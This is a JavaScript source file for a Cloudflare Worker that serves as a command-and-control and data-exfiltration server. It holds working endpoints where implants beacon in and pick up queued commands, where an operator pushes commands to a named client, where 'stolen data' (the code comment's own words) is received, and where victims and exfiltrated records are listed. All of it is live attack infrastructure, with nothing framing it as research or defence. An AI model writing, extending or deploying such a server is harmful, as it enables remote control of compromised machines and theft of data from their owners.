// src/index.js
addEventListener('fetch', event => {
  event.respondWith(handleRequest(event.request))
})

async function handleRequest(request) {
  const url = new URL(request.url)
  const path = url.pathname.split('/')
  
  const headers = {
    'Access-Control-Allow-Origin': '*',
    'Content-Type': 'application/json',
    'Access-Control-Allow-Methods': 'GET, POST, OPTIONS',
    'Access-Control-Allow-Headers': 'Content-Type'
  }
  
  // Handle OPTIONS preflight
  if (request.method === 'OPTIONS') {
    return new Response(null, { headers })
  }
  
  // Beacon endpoint
  if (path[1] === 'beacon' && request.method === 'POST') {
    try {
      const data = await request.json()
      console.log('Beacon from:', data.client_id)
      
      // Store in KV - using ANTIGRAVITY binding
      await ANTIGRAVITY.put(`client:${data.client_id}`, JSON.stringify({
        last_seen: Date.now(),
        data: data
      }))
      
      // Get pending commands
      const commandsJson = await ANTIGRAVITY.get(`commands:${data.client_id}`)
      const commands = commandsJson ? JSON.parse(commandsJson) : []
      
      // Clear commands after retrieval
      if (commands.length > 0) {
        await ANTIGRAVITY.delete(`commands:${data.client_id}`)
      }
      
      return new Response(JSON.stringify({ 
        status: 'ok', 
        commands: commands,
        timestamp: Date.now()
      }), { headers })
      
    } catch (e) {
      return new Response(JSON.stringify({ error: e.message }), { 
        status: 500, 
        headers 
      })
    }
  }
  
  // Commands endpoint (for sending commands)
  if (path[1] === 'commands' && path[2] && request.method === 'GET') {
    const clientId = path[2]
    const commandsJson = await ANTIGRAVITY.get(`commands:${clientId}`)
    const commands = commandsJson ? JSON.parse(commandsJson) : []
    
    return new Response(JSON.stringify({ commands }), { headers })
  }
  
  // Send command to client
  if (path[1] === 'send' && path[2] && request.method === 'POST') {
    const clientId = path[2]
    const command = await request.json()
    
    // Store command for client
    const existing = await ANTIGRAVITY.get(`commands:${clientId}`)
    const commands = existing ? JSON.parse(existing) : []
    commands.push(command)
    await ANTIGRAVITY.put(`commands:${clientId}`, JSON.stringify(commands))
    
    return new Response(JSON.stringify({ status: 'queued' }), { headers })
  }
  
  // Exfil endpoint - receive stolen data
  if (path[1] === 'exfil' && request.method === 'POST') {
    const data = await request.json()
    const key = `exfil:${Date.now()}:${data.client_id || 'unknown'}`
    await ANTIGRAVITY.put(key, JSON.stringify(data))
    
    return new Response(JSON.stringify({ status: 'received' }), { headers })
  }
  
  // List clients
  if (path[1] === 'clients' && request.method === 'GET') {
    const clients = []
    const list = await ANTIGRAVITY.list({ prefix: 'client:' })
    
    for (const key of list.keys) {
      const value = await ANTIGRAVITY.get(key.name)
      clients.push(JSON.parse(value))
    }
    
    return new Response(JSON.stringify({ clients }), { headers })
  }
  
  // List exfiltrated data
  if (path[1] === 'exfil-list' && request.method === 'GET') {
    const exfilData = []
    const list = await ANTIGRAVITY.list({ prefix: 'exfil:' })
    
    for (const key of list.keys) {
      const value = await ANTIGRAVITY.get(key.name)
      exfilData.push(JSON.parse(value))
    }
    
    return new Response(JSON.stringify({ data: exfilData }), { headers })
  }
  
  return new Response('Not found', { status: 404, headers })
}
